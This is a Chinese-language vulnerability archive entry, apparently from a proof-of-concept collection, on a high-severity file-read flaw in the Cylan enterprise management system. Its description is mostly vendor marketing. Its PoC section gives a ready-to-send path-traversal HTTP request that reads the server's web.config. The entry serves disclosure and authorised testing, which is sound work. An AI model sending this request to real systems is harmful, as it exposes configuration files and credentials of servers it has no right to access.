---
title: 赛蓝企业管理系统 GetJSFile 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: 赛蓝
product: 赛蓝企业管理系统
published: '2024-07-26'
poc: Public
language: http
source: https://gobysec.net/updates#CylanManageSystem
biupoc_url: https://poc.biu.life/ti/7j0aI4o-nRaoIIHn_6pDxtJPFfs-BYPyZOlHFcs4Rri0KkBleT-ZlD7mDaivv6mXOvOTN1dPJpm3og4Tcz_1GbC_V-0V-WXYG1yjPn6yEnc
references:
- https://gobysec.net/updates#CylanManageSystem
---

# 赛蓝企业管理系统 GetJSFile 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7j0aI4o-nRaoIIHn_6pDxtJPFfs-BYPyZOlHFcs4Rri0KkBleT-ZlD7mDaivv6mXOvOTN1dPJpm3og4Tcz_1GbC_V-0V-WXYG1yjPn6yEnc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：赛蓝企业管理系统
- **收录日期**：2024-07-26
- **PoC 状态**：Public

## 描述

深圳市赛蓝科技有限公司，具备行业领先的智能终端硬件开发能力，自主拥有的智能家居品牌“看家王”，以科技让家居更有梦想为品牌愿景，始终践行“让家居生活更智能、更便捷”的使命，坚持品质创新、用户价值为先的核心原则，致力于为用户提供智能、舒适、便捷、安全、节能的家庭智能硬件设备。 “看家王”依托于赛蓝云平台的核心优势，以移动物联网为基础，通过打造多条智能家居产业价值链条，将全方位的为智能家庭构建智能化、数字化、便捷化的生活方式。 目前，“看家王”产品线已囊括智能摄像头、台灯、自动投食机等产品线，并以先导性迅速占领市场，引领2B业务发展。产品获得欧盟RoHS环保认证，不仅在国内畅销，更远销北美、南美、欧洲等海外市场，赢得了广大消费者的一致认可，直接为国内外消费者带来便携化、数字化、智能化生活体验

## PoC

```http
GET /Utility/GetJSFile?filePath=../web.config HTTP/1.1
Host: 
Accept: */*
Accept-Encoding: gzip
Accept-Language: en
Connection: keep-alive
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 12_1_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3.5 Safari/605.1.15
```

独立文件：[`pocs/2024/2024_赛蓝企业管理系统-getjsfile-文件读取漏洞.http`](../../pocs/2024/2024_赛蓝企业管理系统-getjsfile-文件读取漏洞.http)


## 参考链接

- https://gobysec.net/updates#CylanManageSystem
